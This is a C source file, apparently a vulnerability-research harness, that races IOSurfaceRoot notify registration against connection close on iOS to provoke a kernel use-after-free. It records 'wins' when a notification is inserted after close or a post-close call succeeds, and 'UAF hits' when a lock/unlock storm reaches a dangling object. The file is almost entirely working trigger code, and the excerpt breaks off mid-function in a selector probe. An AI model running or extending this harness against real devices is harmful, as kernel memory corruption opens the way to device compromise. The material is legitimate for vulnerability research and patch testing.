/*
 * race_harness.c — IOSurfaceRoot notify/close race harness.
 *
 * Dispatch forms recovered from the target kernelcache:
 *   sel13: struct40 output
 *   sel14: two scalar inputs
 *   sel15: two scalar inputs
 *   sel16: one scalar input -> one scalar output
 *   sel17: async reference + struct24 input, no outputs
 *   sel18: struct24 input, no outputs
 *   sel19: variable-size NUL-terminated input
 *
 * RACE_STUB builds a deterministic userspace model for CI.
 * The normal build uses IOKit and is intended for the matching device build.
 */

#include "race_harness.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <errno.h>
#include <inttypes.h>
#include <pthread.h>
#include <time.h>
#include <unistd.h>

#include "rh_barrier.h"

#if defined(RACE_STUB)
#define RH_KERNEL_MODEL 1
#else
#define RH_KERNEL_MODEL 0
#endif

#if !RH_KERNEL_MODEL

#include <mach/mach.h>
#include <CoreFoundation/CoreFoundation.h>
#include <IOKit/IOKitLib.h>

#ifndef kIOMainPortDefault
#define kIOMainPortDefault MACH_PORT_NULL
#endif

#if __has_include(<IOSurface/IOSurface.h>)
#include <IOSurface/IOSurface.h>
#elif __has_include(<IOSurface/IOSurfaceAPI.h>)
#include <IOSurface/IOSurfaceAPI.h>
#else
typedef struct __IOSurface *IOSurfaceRef;

extern IOSurfaceRef IOSurfaceCreate(CFDictionaryRef properties);
extern kern_return_t IOSurfaceLock(
    IOSurfaceRef surface,
    uint32_t options,
    uint32_t *seed
);
extern kern_return_t IOSurfaceUnlock(
    IOSurfaceRef surface,
    uint32_t options,
    uint32_t *seed
);

extern CFStringRef kIOSurfaceWidth;
extern CFStringRef kIOSurfaceHeight;
extern CFStringRef kIOSurfaceBytesPerRow;
extern CFStringRef kIOSurfacePixelFormat;
#endif

/* Some iOS SDK header variants do not expose this declaration. */
extern uint32_t IOSurfaceGetID(IOSurfaceRef surface);

#endif /* !RH_KERNEL_MODEL */

#define RH_STATE_FILE "race_state.txt"
#define RH_LOG_FILE   "race_log.txt"

#define RH_KERN_SUCCESS   0
#define RH_KERN_OPEN_FAIL (-1)
#define RH_KERN_UC_FREED  (-1002)

/* ---------------------------------------------------------------------- */
/* Time and logging                                                       */
/* ---------------------------------------------------------------------- */

static FILE *g_log;
static pthread_mutex_t g_log_mtx = PTHREAD_MUTEX_INITIALIZER;
static uint64_t g_iter_cur;
static uint64_t g_delay_cur;
static volatile int g_stop_flag;

static char g_state_path[512];
static char g_log_path[512];

static uint64_t now_ns(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);

    return (uint64_t)ts.tv_sec * 1000000000ull +
           (uint64_t)ts.tv_nsec;
}

static void sleep_us(uint64_t us)
{
    struct timespec ts;

    ts.tv_sec = (time_t)(us / 1000000ull);
    ts.tv_nsec = (long)((us % 1000000ull) * 1000ull);

    nanosleep(&ts, NULL);
}

static void rlog(const char *fmt, ...)
{
    va_list ap;
    struct timespec ts;
    struct tm tm;
    time_t t;

    clock_gettime(CLOCK_REALTIME, &ts);
    t = ts.tv_sec;
    gmtime_r(&t, &tm);

    pthread_mutex_lock(&g_log_mtx);

    if (g_log) {
        fprintf(
            g_log,
            "[%04d-%02d-%02dT%02d:%02d:%02d.%03ldZ]"
            "[iter=%" PRIu64 " d=%" PRIu64 "us] ",
            tm.tm_year + 1900,
            tm.tm_mon + 1,
            tm.tm_mday,
            tm.tm_hour,
            tm.tm_min,
            tm.tm_sec,
            ts.tv_nsec / 1000000,
            g_iter_cur,
            g_delay_cur
        );

        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);

        fputc('\n', g_log);
        fflush(g_log);
    }

    pthread_mutex_unlock(&g_log_mtx);
}

/* ---------------------------------------------------------------------- */
/* Persistent sweep state                                                 */
/* ---------------------------------------------------------------------- */

typedef struct {
    int version;
    int phase;

    uint64_t delay_us;
    uint64_t delay_min_us;
    uint64_t delay_max_us;
    uint64_t delay_step_us;

    uint64_t iters_done;
    uint64_t iters_total;

    uint64_t wins_p1;
    uint64_t wins_p2;
    uint64_t uaf_hits;

    uint64_t last_win_iter;
    uint64_t last_win_delay_us;
} rh_state_t;

static int state_save(const rh_state_t *st)
{
    char tmp[560];
    FILE *f;

    snprintf(tmp, sizeof(tmp), "%s.tmp", g_state_path);

    f = fopen(tmp, "w");
    if (!f)
        return -1;

    fprintf(f, "version=%d\n", st->version);
    fprintf(f, "phase=%d\n", st->phase);
    fprintf(f, "delay_us=%" PRIu64 "\n", st->delay_us);
    fprintf(f, "delay_min_us=%" PRIu64 "\n", st->delay_min_us);
    fprintf(f, "delay_max_us=%" PRIu64 "\n", st->delay_max_us);
    fprintf(f, "delay_step_us=%" PRIu64 "\n", st->delay_step_us);
    fprintf(f, "iters_done=%" PRIu64 "\n", st->iters_done);
    fprintf(f, "iters_total=%" PRIu64 "\n", st->iters_total);
    fprintf(f, "wins_p1=%" PRIu64 "\n", st->wins_p1);
    fprintf(f, "wins_p2=%" PRIu64 "\n", st->wins_p2);
    fprintf(f, "uaf_hits=%" PRIu64 "\n", st->uaf_hits);
    fprintf(f, "last_win_iter=%" PRIu64 "\n", st->last_win_iter);
    fprintf(
        f,
        "last_win_delay_us=%" PRIu64 "\n",
        st->last_win_delay_us
    );

    if (fclose(f) != 0)
        return -1;

    /* Atomic replacement within the same directory. */
    return rename(tmp, g_state_path);
}

static int state_load(rh_state_t *st)
{
    FILE *f;
    char line[128];

    f = fopen(g_state_path, "r");
    if (!f)
        return -1;

    memset(st, 0, sizeof(*st));
    st->version = -1;

    while (fgets(line, sizeof(line), f)) {
        char *nl;
        char *eq;
        const char *k;
        const char *v;

        nl = strchr(line, '\n');
        if (nl)
            *nl = '\0';

        eq = strchr(line, '=');
        if (!eq)
            continue;

        *eq = '\0';
        k = line;
        v = eq + 1;

        if (!strcmp(k, "version"))
            st->version = atoi(v);
        else if (!strcmp(k, "phase"))
            st->phase = atoi(v);
        else if (!strcmp(k, "delay_us"))
            st->delay_us = strtoull(v, NULL, 10);
        else if (!strcmp(k, "delay_min_us"))
            st->delay_min_us = strtoull(v, NULL, 10);
        else if (!strcmp(k, "delay_max_us"))
            st->delay_max_us = strtoull(v, NULL, 10);
        else if (!strcmp(k, "delay_step_us"))
            st->delay_step_us = strtoull(v, NULL, 10);
        else if (!strcmp(k, "iters_done"))
            st->iters_done = strtoull(v, NULL, 10);
        else if (!strcmp(k, "iters_total"))
            st->iters_total = strtoull(v, NULL, 10);
        else if (!strcmp(k, "wins_p1"))
            st->wins_p1 = strtoull(v, NULL, 10);
        else if (!strcmp(k, "wins_p2"))
            st->wins_p2 = strtoull(v, NULL, 10);
        else if (!strcmp(k, "uaf_hits"))
            st->uaf_hits = strtoull(v, NULL, 10);
        else if (!strcmp(k, "last_win_iter"))
            st->last_win_iter = strtoull(v, NULL, 10);
        else if (!strcmp(k, "last_win_delay_us"))
            st->last_win_delay_us = strtoull(v, NULL, 10);
    }

    fclose(f);

    return st->version == 1 ? 0 : -1;
}

int rh_reset_state(void)
{
    if (unlink(g_state_path) != 0 && errno != ENOENT)
        return -1;

    return 0;
}

/* ---------------------------------------------------------------------- */
/* Deterministic model used by RACE_STUB                                  */
/* ---------------------------------------------------------------------- */

#if RH_KERNEL_MODEL

typedef struct node_s {
    struct node_s *prev;
    struct node_s *next;
    int client_id;
} node_t;

#define MODEL_MAX_CLIENTS 64
#define MODEL_MAX_NODES   256

typedef struct {
    int used;
    int closed;
    int close_started;
    int freed;
    int async_refs;

    node_t *nodes[MODEL_MAX_NODES];
} model_client_t;

typedef struct {
    node_t nodes[MODEL_MAX_NODES];
    int node_used[MODEL_MAX_NODES];

    model_client_t cl[MODEL_MAX_CLIENTS];

    volatile int close_done;
    int queue_at_close;
    int dangling_nodes;

    uint64_t close_window_us;
    int uaf_hit;

    pthread_mutex_t mtx;
} model_t;

static model_t M = {
    .mtx = PTHREAD_MUTEX_INITIALIZER
};

typedef model_client_t *rh_conn_t;

static void model_reset(void)
{
    pthread_mutex_lock(&M.mtx);

    memset(M.nodes, 0, sizeof(M.nodes));
    memset(M.node_used, 0, sizeof(M.node_used));
    memset(M.cl, 0, sizeof(M.cl));

    M.close_done = 0;
    M.queue_at_close = 0;
    M.dangling_nodes = 0;
    M.uaf_hit = 0;
    M.close_window_us = 800;

    pthread_mutex_unlock(&M.mtx);
}

static model_client_t *model_new_client(void)
{
    model_client_t *result = NULL;
    int i;

    pthread_mutex_lock(&M.mtx);

    for (i = 0; i < MODEL_MAX_CLIENTS; i++) {
        if (!M.cl[i].used) {
            memset(&M.cl[i], 0, sizeof(M.cl[i]));
            M.cl[i].used = 1;
            result = &M.cl[i];
            break;
        }
    }

    pthread_mutex_unlock(&M.mtx);

    return result;
}

static node_t *model_alloc_node(int client_id)
{
    int i;

    for (i = 0; i < MODEL_MAX_NODES; i++) {
        if (!M.node_used[i]) {
            M.node_used[i] = 1;
            M.nodes[i].client_id = client_id;
            return &M.nodes[i];
        }
    }

    return NULL;
}

static int model_set_notify(model_client_t *cl, int hold_alive)
{
    node_t *node;
    int i;

    pthread_mutex_lock(&M.mtx);

    if (cl->freed) {
        pthread_mutex_unlock(&M.mtx);
        return RH_KERN_UC_FREED;
    }

    if (cl->close_started && !M.close_done) {
        M.queue_at_close = 1;
        pthread_mutex_unlock(&M.mtx);
        return RH_KERN_SUCCESS;
    }

    node = model_alloc_node((int)(cl - M.cl));
    if (!node) {
        pthread_mutex_unlock(&M.mtx);
        return -1;
    }

    if (cl->closed)
        M.dangling_nodes++;

    for (i = 0; i < MODEL_MAX_NODES; i++) {
        if (!cl->nodes[i]) {
            cl->nodes[i] = node;
            break;
        }
    }

    if (hold_alive)
        cl->async_refs++;

    pthread_mutex_unlock(&M.mtx);

    return RH_KERN_SUCCESS;
}

static void model_flush_close_queue(model_client_t *cl)
{
    pthread_mutex_lock(&M.mtx);

    if (M.queue_at_close && !cl->freed) {
        if (model_alloc_node((int)(cl - M.cl)))
            M.dangling_nodes++;

        cl->async_refs++;
        M.queue_at_close = 0;
    }

    pthread_mutex_unlock(&M.mtx);
}

static int model_service_close(model_client_t *cl)
{
    int i;

    pthread_mutex_lock(&M.mtx);

    if (!cl->used || cl->closed) {
        pthread_mutex_unlock(&M.mtx);
        return RH_KERN_SUCCESS;
    }

    cl->close_started = 1;
    M.close_done = 0;

    pthread_mutex_unlock(&M.mtx);

    sleep_us(M.close_window_us);

    pthread_mutex_lock(&M.mtx);

    for (i = 0; i < MODEL_MAX_NODES; i++) {
        if (cl->nodes[i]) {
            int index = (int)(cl->nodes[i] - M.nodes);

            M.node_used[index] = 0;
            cl->nodes[i] = NULL;
        }
    }

    M.close_done = 1;

    pthread_mutex_unlock(&M.mtx);

    sleep_us(M.close_window_us / 2 + 1);

    model_flush_close_queue(cl);
    cl->closed = 1;

    return RH_KERN_SUCCESS;
}

static void model_release_wake(model_client_t *cl)
{
    pthread_mutex_lock(&M.mtx);

    cl->async_refs = 0;

    if (cl->closed && cl->used && !cl->freed)
        cl->freed = 1;

    pthread_mutex_unlock(&M.mtx);
}

static int model_signal_walk(void)
{
    int i;

    pthread_mutex_lock(&M.mtx);

    for (i = 0; i < MODEL_MAX_NODES; i++) {
        int client_id;

        if (!M.node_used[i])
            continue;

        client_id = M.nodes[i].client_id;

        if (M.cl[client_id].freed) {
            M.uaf_hit = 1;
            pthread_mutex_unlock(&M.mtx);
            return -1;
        }
    }

    pthread_mutex_unlock(&M.mtx);

    return 0;
}

static void kern_iter_begin(void)
{
    model_reset();
}

static rh_conn_t kern_open(void)
{
    return model_new_client();
}

static int kern_set_notify(rh_conn_t conn)
{
    return model_set_notify(conn, 1);
}

static int kern_close(rh_conn_t conn)
{
    return model_service_close(conn);
}

static void kern_release_wake(rh_conn_t conn)
{
    model_release_wake(conn);
}

static void kern_iter_cleanup(rh_conn_t conn)
{
    (void)conn;
}

static int kern_signal_walk(void)
{
    return model_signal_walk();
}

static int kern_p1_pending(void)
{
    return M.queue_at_close;
}

static int kern_dangling(void)
{
    return M.dangling_nodes;
}

#else

/* ---------------------------------------------------------------------- */
/* Real IOKit backend                                                     */
/* ---------------------------------------------------------------------- */

typedef struct {
    io_connect_t conn;
    mach_port_t wake;
    int wake_valid;

    /*
     * Keep the source surface alive until the iteration has finished.
     * Releasing it immediately after registration could introduce an
     * unrelated lifetime bug and obscure the clientClose experiment.
     */
    IOSurfaceRef notify_surface;
    uint32_t notify_surface_id;
    uint64_t notify_event_key;
} rh_conn_rec;

static rh_conn_rec g_conn;
typedef rh_conn_rec *rh_conn_t;

static IOSurfaceRef rh_make_surface(void)
{
    CFStringRef keys[4];
    int32_t values[4];
    CFNumberRef numbers[4];
    const void *dict_keys[4];
    const void *dict_values[4];

    CFDictionaryRef properties;
    IOSurfaceRef surface;
    int i;

    keys[0] = kIOSurfaceWidth;
    keys[1] = kIOSurfaceHeight;
    keys[2] = kIOSurfaceBytesPerRow;
    keys[3] = kIOSurfacePixelFormat;

    values[0] = 64;
    values[1] = 64;
    values[2] = 256;
    values[3] = (int32_t)'BGRA';

    for (i = 0; i < 4; i++) {
        numbers[i] = CFNumberCreate(
            NULL,
            kCFNumberSInt32Type,
            &values[i]
        );

        dict_keys[i] = keys[i];
        dict_values[i] = numbers[i];
    }

    properties = CFDictionaryCreate(
        NULL,
        dict_keys,
        dict_values,
        4,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks
    );

    surface = properties ? IOSurfaceCreate(properties) : NULL;

    for (i = 0; i < 4; i++) {
        if (numbers[i])
            CFRelease(numbers[i]);
    }

    if (properties)
        CFRelease(properties);

    return surface;
}

static void kern_iter_begin(void)
{
    memset(&g_conn, 0, sizeof(g_conn));
}

static rh_conn_t kern_open(void)
{
    io_service_t service;
    kern_return_t kr;

    service = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot")
    );

    if (!service) {
        rlog("open: IOSurfaceRoot not found");
        return NULL;
    }

    kr = IOServiceOpen(
        service,
        mach_task_self(),
        0,
        &g_conn.conn
    );

    IOObjectRelease(service);

    if (kr != KERN_SUCCESS) {
        rlog("open: IOServiceOpen rc=0x%x", kr);
        return NULL;
    }

    kr = mach_port_allocate(
        mach_task_self(),
        MACH_PORT_RIGHT_RECEIVE,
        &g_conn.wake
    );

    if (kr == KERN_SUCCESS) {
        kr = mach_port_insert_right(
            mach_task_self(),
            g_conn.wake,
            g_conn.wake,
            MACH_MSG_TYPE_MAKE_SEND
        );
    }

    g_conn.wake_valid = (kr == KERN_SUCCESS);

    if (kr != KERN_SUCCESS) {
        rlog("open: wake-port setup rc=0x%x", kr);
        IOServiceClose(g_conn.conn);
        g_conn.conn = MACH_PORT_NULL;
        return NULL;
    }

    return &g_conn;
}

/*
 * sel16:
 *   scalarInputCount  = 1
 *   structureInputSize = 0
 *   scalarOutputCount = 1
 *   structureOutputSize = 0
 */
static int rh_get_event_key(
    io_connect_t conn,
    uint32_t surface_id,
    uint64_t *key_out
)
{
    uint64_t input[1];
    uint64_t output[1];
    uint32_t output_count;
    kern_return_t kr;

    input[0] = surface_id;
    output[0] = 0;
    output_count = 1;

    if (key_out)
        *key_out = 0;

    kr = IOConnectCallMethod(
        conn,
        16,
        input,
        1,
        NULL,
        0,
        output,
        &output_count,
        NULL,
        NULL
    );

    if (kr == KERN_SUCCESS &&
        output_count >= 1 &&
        key_out) {
        *key_out = output[0];
    }

    return kr == KERN_SUCCESS
        ? RH_KERN_SUCCESS
        : -(int)kr;
}

/*
 * sel17:
 *   scalarInputCount = 0
 *   structureInputSize = 24
 *   asyncReferenceCount = 1
 *   scalarOutputCount = 0
 *   structureOutputSize = 0
 *
 * Input layout used by the current analysis:
 *   +0x00 data
 *   +0x08 event key
 *   +0x10 refcon
 */
static int rh_call_set_notify_raw(
    io_connect_t conn,
    mach_port_t wake,
    uint32_t selector,
    uint64_t event_key,
    uint64_t refcon,
    int with_wake
)
{
    uint64_t references[1];
    uint64_t input24[3];
    kern_return_t kr;

    references[0] = refcon;

    input24[0] = 0;
    input24[1] = event_key;
    input24[2] = refcon;

    if (with_wake) {
        kr = IOConnectCallAsyncMethod(
            conn,
            selector,
            wake,
            references,
            1,
            NULL,
            0,
            input24,
            sizeof(input24),
            NULL,
            NULL,
            NULL,
            NULL
        );
    } else {
        kr = IOConnectCallMethod(
            conn,
            selector,
            NULL,
            0,
            input24,
            sizeof(input24),
            NULL,
            NULL,
            NULL,
            NULL
        );
    }

    return kr == KERN_SUCCESS
        ? RH_KERN_SUCCESS
        : -(int)kr;
}

int rh_user_set_notify_override(
    unsigned conn,
    unsigned selector,
    uint64_t event_key,
    uint64_t refcon
)
{
    return rh_call_set_notify_raw(
        (io_connect_t)(uintptr_t)conn,
        g_conn.wake,
        selector ? selector : 17,
        event_key,
        refcon,
        1
    );
}

static int kern_set_notify(rh_conn_t conn)
{
    uint64_t key;
    int rc;

    (void)conn;

    /*
     * Prepare the surface and key once per connection. Both P1 and P2
     * then use the same retained source object.
     */
    if (!g_conn.notify_surface) {
        g_conn.notify_surface = rh_make_surface();

        if (!g_conn.notify_surface) {
            rlog("set_notify: IOSurfaceCreate failed");
            return -1;
        }

        g_conn.notify_surface_id =
            IOSurfaceGetID(g_conn.notify_surface);

        if (!g_conn.notify_surface_id) {
            rlog("set_notify: IOSurfaceGetID returned zero");
            return -1;
        }

        rc = rh_get_event_key(
            g_conn.conn,
            g_conn.notify_surface_id,
            &key
        );

        if (rc != RH_KERN_SUCCESS) {
            rlog(
                "set_notify: sel16 surface=0x%x rc=%d raw=0x%x",
                g_conn.notify_surface_id,
                rc,
                (unsigned int)(-rc)
            );
            return rc;
        }

        g_conn.notify_event_key = key;

        rlog(
            "set_notify: surface=0x%x event_key=0x%llx",
            g_conn.notify_surface_id,
            (unsigned long long)key
        );
    }

    return rh_user_set_notify_override(
        (unsigned)(uintptr_t)g_conn.conn,
        17,
        g_conn.notify_event_key,
        0x41414141ull
    );
}

static int kern_close(rh_conn_t conn)
{
    kern_return_t kr;

    (void)conn;

    kr = IOServiceClose(g_conn.conn);

    /*
     * Do not clear g_conn.conn here. The post-close phase deliberately
     * reuses the userspace port name to test whether it remains usable.
     */
    return kr == KERN_SUCCESS
        ? RH_KERN_SUCCESS
        : -(int)kr;
}

static void kern_release_wake(rh_conn_t conn)
{
    (void)conn;

    if (g_conn.wake_valid) {
        mach_port_mod_refs(
            mach_task_self(),
            g_conn.wake,
            MACH_PORT_RIGHT_SEND,
            -1
        );

        mach_port_mod_refs(
            mach_task_self(),
            g_conn.wake,
            MACH_PORT_RIGHT_RECEIVE,
            -1
        );

        g_conn.wake_valid = 0;
        g_conn.wake = MACH_PORT_NULL;
    }

    if (g_conn.conn != MACH_PORT_NULL) {
        mach_port_deallocate(
            mach_task_self(),
            g_conn.conn
        );

        g_conn.conn = MACH_PORT_NULL;
    }
}

static void kern_iter_cleanup(rh_conn_t conn)
{
    (void)conn;

    /*
     * Release the source surface only after close, post-close testing,
     * wake-port teardown and the signal-path walk have completed.
     */
    if (g_conn.notify_surface) {
        CFRelease(g_conn.notify_surface);
        g_conn.notify_surface = NULL;
    }

    g_conn.notify_surface_id = 0;
    g_conn.notify_event_key = 0;
}

static int kern_signal_walk_once(void)
{
    IOSurfaceRef surface;
    int i;

    surface = rh_make_surface();
    if (!surface)
        return 0;

    for (i = 0; i < 64; i++) {
        IOSurfaceLock(surface, 0, NULL);
        IOSurfaceUnlock(surface, 0, NULL);
    }

    CFRelease(surface);

    return 0;
}

static int kern_signal_walk(void)
{
    return kern_signal_walk_once();
}

static int kern_p1_pending(void)
{
    return 0;
}

static int kern_dangling(void)
{
    return 0;
}

#endif /* RH_KERNEL_MODEL */

/* ---------------------------------------------------------------------- */
/* Race engine                                                            */
/* ---------------------------------------------------------------------- */

enum {
    OUT_NONE       = 1 << 0,
    OUT_WIN_P1     = 1 << 1,
    OUT_WIN_P2_RC0 = 1 << 2,
    OUT_PORT_DEAD  = 1 << 3,
    OUT_UAF_HIT    = 1 << 4
};

static void outcome_names(int mask, char *buf, size_t size)
{
    size_t length;

    if (!size)
        return;

    buf[0] = '\0';

    if (mask & OUT_NONE)
        strncat(buf, "none ", size - strlen(buf) - 1);

    if (mask & OUT_WIN_P1)
        strncat(
            buf,
            "WIN_P1_INSERT_AFTER_CLOSE ",
            size - strlen(buf) - 1
        );

    if (mask & OUT_WIN_P2_RC0)
        strncat(
            buf,
            "WIN_P2_RC0_DANGLING ",
            size - strlen(buf) - 1
        );

    if (mask & OUT_PORT_DEAD)
        strncat(
            buf,
            "P2_CALL_FAILED ",
            size - strlen(buf) - 1
        );

    if (mask & OUT_UAF_HIT)
        strncat(
            buf,
            "UAF_HIT_SIGNAL_PATH ",
            size - strlen(buf) - 1
        );

    length = strlen(buf);

    while (length > 0 && buf[length - 1] == ' ')
        buf[--length] = '\0';
}

typedef struct {
    pthread_barrier_t barrier;
    rh_conn_t conn;

    uint64_t delay_us;
    int jitter_inserter;

    volatile int close_ret;
    volatile int set1_ret;
    volatile int set2_ret;
} iter_ctx_t;

static void *thread_closer(void *opaque)
{
    iter_ctx_t *ctx;
    uint64_t started;

    ctx = (iter_ctx_t *)opaque;

    pthread_barrier_wait(&ctx->barrier);

    if (!ctx->jitter_inserter)
        sleep_us(ctx->delay_us);

    started = now_ns();
    ctx->close_ret = kern_close(ctx->conn);

    rlog(
        "close done rc=%d in %llu ns",
        ctx->close_ret,
        (unsigned long long)(now_ns() - started)
    );

    return NULL;
}

static void *thread_inserter(void *opaque)
{
    iter_ctx_t *ctx;

    ctx = (iter_ctx_t *)opaque;

    pthread_barrier_wait(&ctx->barrier);

    if (ctx->jitter_inserter)
        sleep_us(ctx->delay_us);

    ctx->set1_ret = kern_set_notify(ctx->conn);

    rlog("P1 set_notify sent rc=%d", ctx->set1_ret);

    return NULL;
}

static int run_one_iteration(
    const rh_cfg_t *cfg,
    uint64_t delay_us,
    int *out_mask
)
{
    iter_ctx_t ctx;
    pthread_t inserter_thread;
    pthread_t closer_thread;

    int have_inserter;
    int have_closer;
    int want_p1;
    int want_p2;

    memset(&ctx, 0, sizeof(ctx));

    inserter_thread = 0;
    closer_thread = 0;
    have_inserter = 0;
    have_closer = 0;

    ctx.delay_us = delay_us;
    ctx.jitter_inserter =
        cfg->phase == RH_PHASE_INFLIGHT;

    want_p1 =
        cfg->phase == RH_PHASE_INFLIGHT ||
        cfg->phase == RH_PHASE_BOTH;

    want_p2 =
        cfg->phase == RH_PHASE_POSTCLOSE ||
        cfg->phase == RH_PHASE_BOTH;

    kern_iter_begin();

    ctx.conn = kern_open();
    if (!ctx.conn) {
        rlog("iteration: open failed");
        return -1;
    }

    if (pthread_barrier_init(
            &ctx.barrier,
            NULL,
            1 + (want_p1 ? 1 : 0)
        ) != 0) {
        kern_release_wake(ctx.conn);
        kern_iter_cleanup(ctx.conn);
        return -1;
    }

    *out_mask = 0;

    if (want_p1 &&
        pthread_create(
            &inserter_thread,
            NULL,
            thread_inserter,
            &ctx
        ) == 0) {
        have_inserter = 1;
    }

    if (pthread_create(
            &closer_thread,
            NULL,
            thread_closer,
            &ctx
        ) == 0) {
        have_closer = 1;
    }

    if (have_inserter)
        pthread_join(inserter_thread, NULL);

    if (have_closer)
        pthread_join(closer_thread, NULL);
    else if (!have_inserter)
        kern_close(ctx.conn);

    pthread_barrier_destroy(&ctx.barrier);

    if (want_p1 &&
        !kern_p1_pending() &&
        kern_dangling() > 0) {
        *out_mask |= OUT_WIN_P1;
    }

    if (want_p2) {
        ctx.set2_ret = kern_set_notify(ctx.conn);

        rlog(
            "P2 set_notify post-close rc=%d",
            ctx.set2_ret
        );

        if (ctx.set2_ret == RH_KERN_SUCCESS)
            *out_mask |= OUT_WIN_P2_RC0;
        else
            *out_mask |= OUT_PORT_DEAD;
    }

    if (cfg->hold_ms > 0)
        sleep_us((uint64_t)cfg->hold_ms * 1000ull);

    kern_release_wake(ctx.conn);

    if (cfg->storm_threads > 0) {
        uint64_t deadline;
        int i;

        deadline =
            now_ns() +
            (uint64_t)(
                cfg->storm_ms > 0
                    ? cfg->storm_ms
                    : 200
            ) * 1000000ull;

        for (i = 0;
             i < cfg->storm_threads && !g_stop_flag;
             i++) {
            if (kern_signal_walk() != 0) {
                *out_mask |= OUT_UAF_HIT;

                rlog(
                    "*** UAF HIT in signal path "
                    "(storm worker %d) ***",
                    i
                );
                break;
            }

            if (now_ns() > deadline)
                break;
        }
    }

    /*
     * The registered source surface must remain alive through all of
     * the operations above.
     */
    kern_iter_cleanup(ctx.conn);

    if (*out_mask == 0)
        *out_mask = OUT_NONE;

    return 0;
}

static uint64_t sweep_next(
    uint64_t current,
    const rh_cfg_t *cfg
)
{
    uint64_t next;

    if (cfg->delay_step_us == 0)
        return current;

    next = current + cfg->delay_step_us;

    return next > cfg->delay_max_us
        ? cfg->delay_min_us
        : next;
}

int rh_run(const rh_cfg_t *cfg)
{
    rh_state_t state;
    uint64_t delay;
    uint64_t done;
    uint64_t i;
    int resumed;

    if (!cfg)
        return -1;

    g_stop_flag = 0;

    resumed = state_load(&state) == 0;
    done = 0;

    if (!resumed) {
        memset(&state, 0, sizeof(state));

        delay = cfg->delay_min_us;
        state.delay_us = delay;
        state.iters_done = 0;
    } else {
        delay = state.delay_us;
        done = state.iters_done;

        if (done >= cfg->iters) {
            rlog(
                "=== COMPLETE: iters_done=%" PRIu64
                " >= iters=%" PRIu64
                "; reset state for a new run ===",
                done,
                cfg->iters
            );
            return 0;
        }

        rlog(
            "=== RESUME: iter=%" PRIu64
            " delay=%" PRIu64 "us "
            "wins_p1=%" PRIu64
            " wins_p2=%" PRIu64
            " uaf=%" PRIu64 " ===",
            done,
            delay,
            state.wins_p1,
            state.wins_p2,
            state.uaf_hits
        );
    }

    state.version = 1;
    state.phase = (int)cfg->phase;
    state.delay_min_us = cfg->delay_min_us;
    state.delay_max_us = cfg->delay_max_us;
    state.delay_step_us = cfg->delay_step_us;
    state.iters_total = cfg->iters;

    if (!resumed) {
        rlog(
            "=== START phase=%d iters=%" PRIu64
            " sweep=[%" PRIu64 "..%" PRIu64
            "] step=%" PRIu64 " ===",
            state.phase,
            cfg->iters,
            cfg->delay_min_us,
            cfg->delay_max_us,
            cfg->delay_step_us
        );
    }

    for (i = done;
         i < cfg->iters && !g_stop_flag;
         i++) {
        int mask;
        int rc;
        uint64_t started;
        uint64_t duration;
        char names[160];

        mask = 0;
        g_iter_cur = i;
        g_delay_cur = delay;

        started = now_ns();
        rc = run_one_iteration(cfg, delay, &mask);
        duration = now_ns() - started;

        if (rc == 0) {
            if (mask & OUT_WIN_P1)
                state.wins_p1++;

            if (mask & OUT_WIN_P2_RC0)
                state.wins_p2++;

            if (mask & OUT_UAF_HIT)
                state.uaf_hits++;

            if (mask &
                (OUT_WIN_P1 |
                 OUT_WIN_P2_RC0 |
                 OUT_UAF_HIT)) {
                state.last_win_iter = i;
                state.last_win_delay_us = delay;
            }
        }

        state.delay_us = delay;
        state.iters_done = i + 1;

        state_save(&state);

        outcome_names(mask, names, sizeof(names));

        rlog(
            "iter %" PRIu64 "/%" PRIu64
            " delay=%" PRIu64
            "us outcome=%s dur=%" PRIu64 "ns",
            i + 1,
            cfg->iters,
            delay,
            names,
            duration
        );

        delay = sweep_next(delay, cfg);
    }

    rlog(
        "=== FINISH: iters=%" PRIu64
        " wins_p1=%" PRIu64
        " wins_p2=%" PRIu64
        " uaf=%" PRIu64 " ===",
        state.iters_done,
        state.wins_p1,
        state.wins_p2,
        state.uaf_hits
    );

    return 0;
}

void rh_stop(void)
{
    g_stop_flag = 1;
}

uint64_t rh_current_iter(void)
{
    return g_iter_cur;
}

uint64_t rh_current_delay_us(void)
{
    return g_delay_cur;
}

int rh_init(const char *state_dir)
{
    static char directory[480];
    size_t length;

    if (!state_dir)
        return -1;

    snprintf(directory, sizeof(directory), "%s", state_dir);

    length = strlen(directory);

    while (length > 1 &&
           directory[length - 1] == '/') {
        directory[--length] = '\0';
    }

    snprintf(
        g_state_path,
        sizeof(g_state_path),
        "%s/%s",
        directory,
        RH_STATE_FILE
    );

    snprintf(
        g_log_path,
        sizeof(g_log_path),
        "%s/%s",
        directory,
        RH_LOG_FILE
    );

    if (!g_log)
        g_log = fopen(g_log_path, "a");

    return g_log ? 0 : -1;
}

void rh_deinit(void)
{
    pthread_mutex_lock(&g_log_mtx);

    if (g_log) {
        fclose(g_log);
        g_log = NULL;
    }

    pthread_mutex_unlock(&g_log_mtx);
}

/* ---------------------------------------------------------------------- */
/* Correct dispatch-form probe                                            */
/* ---------------------------------------------------------------------- */

int rh_probe_selectors(void)
{
    rlog(
        "=== PROBE: final dispatch forms; "
        "outputs NULL where c2/c3 are zero ==="
    );

#if !RH_KERNEL_MODEL
    {
        io_service_t service;
        io_connect_t conn;
        mach_port_t wake;
        kern_return_t kr;

        IOSurfaceRef surface;
        uint32_t surface_id;
        uint64_t event_key;

        surface = NULL;
        surface_id = 0;
        event_key = 0;
        wake = MACH_PORT_NULL;
        conn = MACH_PORT_NULL;

        service = IOServiceGetMatchingService(
            kIOMainPortDefault,
            IOServiceMatching("IOSurfaceRoot")
        );

        if (!service) {
            rlog("probe: IOSurfaceRoot not found");
            return -1;
        }

        kr = IOServiceOpen(
            service,
            mach_task_self(),
            0,
            &conn
        );

        IOObjectRelease(service);

        if (kr != KERN_SUCCESS) {
            rlog("probe: IOServiceOpen rc=0x%x", kr);
            return -1;
        }

        kr = mach_port_allocate(
            mach_task_self(),
            MACH_PORT_RIGHT_RECEIVE,
            &wake
        );

        if (kr == KERN_SUCCESS) {
            kr = mach_port_insert_right(
                mach_task_self(),
                wake,
                wake,
                MACH_MSG_TYPE_MAKE_SEND
            );
        }

